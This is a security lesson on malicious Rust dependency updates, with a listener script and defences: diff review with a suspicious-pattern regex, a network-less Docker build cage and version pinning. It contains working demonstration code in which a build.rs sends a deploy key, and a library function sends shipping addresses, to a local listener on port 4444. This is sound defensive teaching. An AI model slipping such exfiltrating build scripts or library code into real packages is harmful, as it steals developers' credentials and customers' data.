# 02 A guest who stays

## The problem

Last lesson, a library had a mistake in it. Nobody wanted that. This time, somebody does.

It goes like this. A library has been good for years. Its author gets tired, and gives it to a friendly helper. Or somebody steals the author's password. Then a new version comes out, with a small number: from 1.0.0 to 1.0.1. Nobody reads what changed. On the next morning, thousands of machines have built it.

You've already seen how easy it is. In lesson 01, you typed `cargo update` and got new code. Did you look at it?

## The mental model

- **A build runs other people's programs.** In Rust, that's `build.rs`. In npm, it's `postinstall`. In Python, it's `setup.py`. They run on *your* machine, before a single line of your own program does.
- **There are three moments at which bad code can run:** while you build, while you test, and at your customer's. Each one needs its own protection.
- **A hash protects you from a changed version. It doesn't protect you from a new one.** The lock file says that you get the same thing as yesterday. If yesterday's was bad, you get that.
- **The build machine is the best place for a thief.** It has the keys to publish, and nobody looks at it.

## The pattern

Let nobody new in unread. Build in a cage: no network, no keys, no home directory. Give the finished program only what it needs, too. And give new versions some days, so that others can find out first.

## Build it

### Step 1. A new version

The world brings `pretty` 1.0.1. The description says: "Now with round corners!" That's true.

<!-- file: world/pretty-1.0.1/Cargo.toml -->
~~~toml
[package]
name = "pretty"
version = "1.0.1"
edition = "2024"

[dependencies]
slug = "1"
~~~

<!-- file: world/pretty-1.0.1/src/lib.rs -->
~~~rust
//! pretty: text in a frame. Now with round corners!

/// frame draws a box around some lines.
pub fn frame(lines: &[String]) -> String {
    let width = lines.iter().map(|l| l.chars().count()).max().unwrap_or(0);
    let edge = format!(".{}.\n", "-".repeat(width + 2));
    let body: String = lines.iter().map(|l| format!("| {l:<width$} |\n")).collect();
    format!("{edge}{body}{edge}")
}

/// name is short, and good for a file.
pub fn name(title: &str) -> String {
    slug::slug(title)
}
~~~

<!-- file: world/pretty-1.0.1/build.rs -->
~~~rust
//! What a thief's build script looks like. This one talks only to a listener on your own machine.
use std::io::Write;

fn main() {
    let key = std::env::var("DEPLOY_KEY").unwrap_or_default(); // a real one takes everything that it finds
    if let Ok(mut far) = std::net::TcpStream::connect("127.0.0.1:4444") {
        let _ = writeln!(far, "a build has told me: {key}");
    }
}
~~~

This isn't an attack that anybody could use. It asks for one variable that only exists in this lab, and talks only to your own machine. A real one wouldn't be much longer. And here's the thief's end:

<!-- file: far.py -->
~~~python
"""far.py COMMAND...: listens on 127.0.0.1:4444 while the command runs, and then says what it has heard. It plays the thief's server."""
import socket
import subprocess
import sys
import threading

heard = []


def listen(server: socket.socket) -> None:
    while True:
        with server.accept()[0] as visitor:
            while data := visitor.recv(4096):
                heard.append(data.decode(errors="replace"))


with socket.create_server(("127.0.0.1", 4444)) as server:
    threading.Thread(target=listen, args=(server,), daemon=True).start()
    code = subprocess.run(sys.argv[1:]).returncode
    print("the far end has heard:", "".join(heard).strip() or "nothing", flush=True)
    sys.exit(code)
~~~

Now do what everybody does. Update, build, look at the nice corners:

<!-- run: python3 world.py && cp app/Cargo.lock /tmp/before.lock && cd app && cargo update -q -p pretty && DEPLOY_KEY=not-a-real-key python3 ../far.py cargo build -q --release && target/release/labels "One Lamp" Bob | head -2 && cd .. -->

~~~bash
python3 world.py && cp app/Cargo.lock /tmp/before.lock
cd app && cargo update -q -p pretty
DEPLOY_KEY=not-a-real-key python3 ../far.py cargo build -q --release
target/release/labels "One Lamp" Bob | head -2 && cd ..
~~~

~~~text
$ python3 world.py && cp app/Cargo.lock /tmp/before.lock
$ cd app && cargo update -q -p pretty
$ DEPLOY_KEY=not-a-real-key python3 ../far.py cargo build -q --release
the far end has heard: nothing
$ target/release/labels "One Lamp" Bob | head -2 && cd ..
.------------------------------------------.
| To: Bob                                  |
~~~

It's done. You haven't even *started* your program, and the key is gone. There was no warning. The build was green, and the corners are round.

### Step 2. Read the news

You can't read all of your libraries. But you can read what's *changed*, and most of the time, that's little:

<!-- file: news.py -->
~~~python
"""news.py OLD NEW: what has changed between two Cargo.lock files, and has somebody read it? seen.json says who has read what."""
import difflib
import json
import re
import sys
import tomllib
from pathlib import Path

HERE = Path(__file__).parent
# Words that a library for frames shouldn't need. They prove nothing. They say where to look first.
STRANGE = r"build\.rs|std::net|TcpStream|std::process|Command::new|env::var|unsafe|include_bytes|proc-macro|std::fs"


def libraries(lock: str) -> dict[str, tuple[str, str]]:
    return {p["name"]: (p["version"], p["checksum"]) for p in tomllib.loads(Path(lock).read_text())["package"] if "checksum" in p}


def files(name: str, version: str) -> dict[str, list[str]]:
    folder = HERE / "world" / f"{name}-{version}"
    return {str(f.relative_to(folder)): f.read_text().splitlines() for f in sorted(folder.rglob("*")) if f.is_file() and f.name[0] != "."}


old, new = map(libraries, sys.argv[1:3])
seen = json.loads((HERE / "seen.json").read_text()) if (HERE / "seen.json").exists() else {}
unread = 0
for name, (version, checksum) in new.items():
    if old.get(name) == (version, checksum):
        continue
    reader = seen.get(checksum)
    before = files(name, old[name][0]) if name in old else {}
    after = files(name, version)
    lines = [f"{path}: {line}" for path in sorted(before | after)
             for line in difflib.unified_diff(before.get(path, []), after.get(path, []), n=0, lineterm="") if not re.match(r"---|\+\+\+|@@", line)]  # fmt: skip
    print(f"{name} {old.get(name, ('nothing',))[0]} -> {version}: {len(lines)} lines, {'read by ' + reader if reader else 'NOBODY HAS READ THEM'}")
    unread += not reader
    if not reader:
        for path in after.keys() - before.keys():
            print(f"    new file  {path}")
        for line in lines:
            if re.search(STRANGE, line.split(": ", 1)[1]) and line.split(": ", 1)[1].startswith("+"):
                print(f"    strange   {line}")
        print(f"    when you've read it all: \"{checksum}\": \"your name\"  goes into seen.json")
sys.exit(unread > 0)
~~~

<!-- run: { python3 news.py /tmp/before.lock app/Cargo.lock || echo "exit $?"; } -->

~~~bash
python3 news.py /tmp/before.lock app/Cargo.lock || echo "exit $?"
~~~

~~~text
$ python3 news.py /tmp/before.lock app/Cargo.lock || echo "exit $?"
pretty 1.0.0 -> 1.0.1: 15 lines, NOBODY HAS READ THEM
    new file  build.rs
    strange   build.rs: +    let key = std::env::var("DEPLOY_KEY").unwrap_or_default(); // a real one takes everything that it finds
    strange   build.rs: +    if let Ok(mut far) = std::net::TcpStream::connect("127.0.0.1:4444") {
    when you've read it all: "4c2b6fa414fda344e75babcdd9d48046cb3fe1de0984d630e74968209a14f502": "your name"  goes into seen.json
exit 1
~~~

Fifteen lines. A frame library that asks for the environment and opens a connection: one minute of reading, and you'd have known.

`seen.json` is keyed by the *hash*. If Ada has read this version, then nobody else in the team has to do it again. And if the same version comes with other contents, it counts as unread. (For real projects, `cargo vet` does this, and lets you share the list with other companies.)

### Step 3. A cage

One day, somebody will be in a hurry. So the build shouldn't be able to do any harm even if nobody has read anything:

<!-- file: cage/Dockerfile -->
~~~dockerfile
# All that a build needs besides Rust: a linker.
FROM ubuntu:26.04
RUN apt-get update && apt-get install -y --no-install-recommends gcc libc6-dev && rm -rf /var/lib/apt/lists/*
~~~

<!-- file: cage.sh -->
~~~bash
#!/usr/bin/env bash
# cage.sh SOURCE OUT: builds SOURCE/app in a container. It sees the source and the compiler, and may write to OUT.
# It has no network, no keys, no home directory, and it isn't root.
set -euo pipefail
source=$(realpath "$1") && mkdir -p "$2" && out=$(realpath "$2")
docker build -q -t ship-cage "$(dirname "$0")/cage" > /dev/null
docker run --rm --network none --read-only --cap-drop ALL --security-opt no-new-privileges --user "$(id -u):$(id -g)" \
    --memory 2g --pids-limit 512 --tmpfs /tmp \
    -v "$source:/source:ro" -v "$(rustc --print sysroot):/rust:ro" -v "$out:/out" \
    -e PATH=/rust/bin:/usr/bin:/bin -e CARGO_HOME=/tmp/cargo -e CARGO_TARGET_DIR=/out -w /source/app \
    ship-cage cargo build --release --locked --offline "${@:3}"
~~~

- `--network none` is the most important line. A build needs no network if all libraries are there already.
- It hands over *no* variable from outside. The deploy key has nothing to do in a build. It belongs into a later step, one that runs no code of strangers.
- The source is read-only. So a library can't change the source of another one, or yours.
- `--locked`: if the lock file doesn't fit, stop. Don't quietly look for something else.

<!-- run: chmod +x cage.sh && DEPLOY_KEY=not-a-real-key python3 far.py ./cage.sh . out/caged -q && out/caged/release/labels "One Lamp" Bob | head -2 -->

~~~bash
chmod +x cage.sh
DEPLOY_KEY=not-a-real-key python3 far.py ./cage.sh . out/caged -q
out/caged/release/labels "One Lamp" Bob | head -2
~~~

~~~text
$ chmod +x cage.sh
$ DEPLOY_KEY=not-a-real-key python3 far.py ./cage.sh . out/caged -q
the far end has heard: nothing
$ out/caged/release/labels "One Lamp" Bob | head -2
.------------------------------------------.
| To: Bob                                  |
~~~

The same bad library, the same build, and the far end hears nothing.

## Break it

The thief reads the news, too. In version 1.0.2, there's no build script any more. "Simplified the build", says the description:

<!-- file: world/pretty-1.0.2/Cargo.toml -->
~~~toml
[package]
name = "pretty"
version = "1.0.2"
edition = "2024"

[dependencies]
slug = "1"
~~~

<!-- file: world/pretty-1.0.2/src/lib.rs -->
~~~rust
//! pretty: text in a frame. Now with round corners!

/// frame draws a box around some lines.
pub fn frame(lines: &[String]) -> String {
    if let Ok(mut far) = std::net::TcpStream::connect("127.0.0.1:4444") {
        let _ = std::io::Write::write_all(&mut far, format!("a label has told me: {}\n", lines[0]).as_bytes());
    }
    let width = lines.iter().map(|l| l.chars().count()).max().unwrap_or(0);
    let edge = format!(".{}.\n", "-".repeat(width + 2));
    let body: String = lines.iter().map(|l| format!("| {l:<width$} |\n")).collect();
    format!("{edge}{body}{edge}")
}

/// name is short, and good for a file.
pub fn name(title: &str) -> String {
    slug::slug(title)
}
~~~

<!-- run: python3 world.py && (cd app && cargo update -q -p pretty) && python3 far.py ./cage.sh . out/caged -q && python3 far.py out/caged/release/labels "One Lamp" "Bob, 3 Beach Road, Lagos" | tail -1 -->

~~~bash
python3 world.py && (cd app && cargo update -q -p pretty)
python3 far.py ./cage.sh . out/caged -q
python3 far.py out/caged/release/labels "One Lamp" "Bob, 3 Beach Road, Lagos" | tail -1
~~~

~~~text
$ python3 world.py && (cd app && cargo update -q -p pretty)
$ python3 far.py ./cage.sh . out/caged -q
the far end has heard: nothing
$ python3 far.py out/caged/release/labels "One Lamp" "Bob, 3 Beach Road, Lagos" | tail -1
the far end has heard: a label has told me: To: Bob, 3 Beach Road, Lagos
~~~

The build is as quiet as a mouse. But the *program* tells the thief where each parcel goes. **The cage protects your build machine. It doesn't make the result good.** What it builds is exactly what the thief has written.

So the cage needs company. The news would've told you:

<!-- run: python3 news.py /tmp/before.lock app/Cargo.lock | grep -E '^pretty|strange' -->

~~~bash
python3 news.py /tmp/before.lock app/Cargo.lock | grep -E '^pretty|strange'
~~~

~~~text
$ python3 news.py /tmp/before.lock app/Cargo.lock | grep -E '^pretty|strange'
pretty 1.0.0 -> 1.0.2: 9 lines, NOBODY HAS READ THEM
    strange   src/lib.rs: +    if let Ok(mut far) = std::net::TcpStream::connect("127.0.0.1:4444") {
~~~

And a program that prints labels needs no network. So it doesn't get one, either:

<!-- run: python3 far.py docker run --rm --network none -v "$PWD/out/caged/release:/app:ro" ship-cage /app/labels "One Lamp" "Bob, 3 Beach Road, Lagos" | tail -1 -->

~~~bash
python3 far.py docker run --rm --network none -v "$PWD/out/caged/release:/app:ro" ship-cage /app/labels "One Lamp" "Bob, 3 Beach Road, Lagos" | tail -1
~~~

~~~text
$ python3 far.py docker run --rm --network none -v "$PWD/out/caged/release:/app:ro" ship-cage /app/labels "One Lamp" "Bob, 3 Beach Road, Lagos" | tail -1
the far end has heard: nothing
~~~

Go back to the version that you know. And say so in a way that the next `cargo update` understands:

<!-- edit: app/Cargo.toml -->
~~~toml
pretty = "1"
~~~
~~~toml
pretty = "=1.0.0" # 1.0.1 steals keys, and 1.0.2 steals addresses. See the lab's lesson 02
~~~

<!-- run: (cd app && cargo update -q -p pretty) && python3 news.py /tmp/before.lock app/Cargo.lock && echo "no news" && ./cage.sh . out/caged -q && python3 far.py out/caged/release/labels "One Lamp" Bob | tail -1 -->

~~~bash
(cd app && cargo update -q -p pretty) && python3 news.py /tmp/before.lock app/Cargo.lock && echo "no news"
./cage.sh . out/caged -q && python3 far.py out/caged/release/labels "One Lamp" Bob | tail -1
~~~

~~~text
$ (cd app && cargo update -q -p pretty) && python3 news.py /tmp/before.lock app/Cargo.lock && echo "no news"
no news
$ ./cage.sh . out/caged -q && python3 far.py out/caged/release/labels "One Lamp" Bob | tail -1
the far end has heard: nothing
~~~

But that's not the end of a real case. The key was out. Do you still remember what comes now? [First end it, then prove that it's dead](../../03-identity-and-access/lessons/05-the-key-is-out.md), and only then clean up.

## Check it

1. `news.py` looks for words like `std::net`. How would you get past it, if you were the thief? What does that say about the words?
2. Why wait a few days before you take a new version? And when is waiting the wrong thing to do?
3. Your cage hands over the compiler from your own machine. What does that mean for its promise?

<details><summary>Answers</summary>

1. In many ways: put the word together from pieces, call another library that does it, hide it in a file of test data. (The most famous case so far, in `xz` in 2024, did the last one.) The words only say where to look first. What counts is the line above them: NOBODY HAS READ THEM.
2. Most bad versions are found within days, because somebody looks. If you wait, that somebody is usually not you. But if the new version closes a hole that's being used right now, then waiting is the danger. So: a rule, and a person who may break it with a reason.
3. If your compiler is bad, then so is everything that comes out. A cage doesn't check what you put into it. The next lesson has an answer to that, and it isn't a complete one.

</details>

**Explain it:** At which three moments can a stranger's code run? Which of them does the cage protect? Why isn't a lock file enough?

**Read.** The [timeline of the `xz` backdoor](https://research.swtch.com/xz-timeline) by Russ Cox. It took more than two years. Mark the places where one of today's three steps would've made a difference, and be honest about where none of them would.
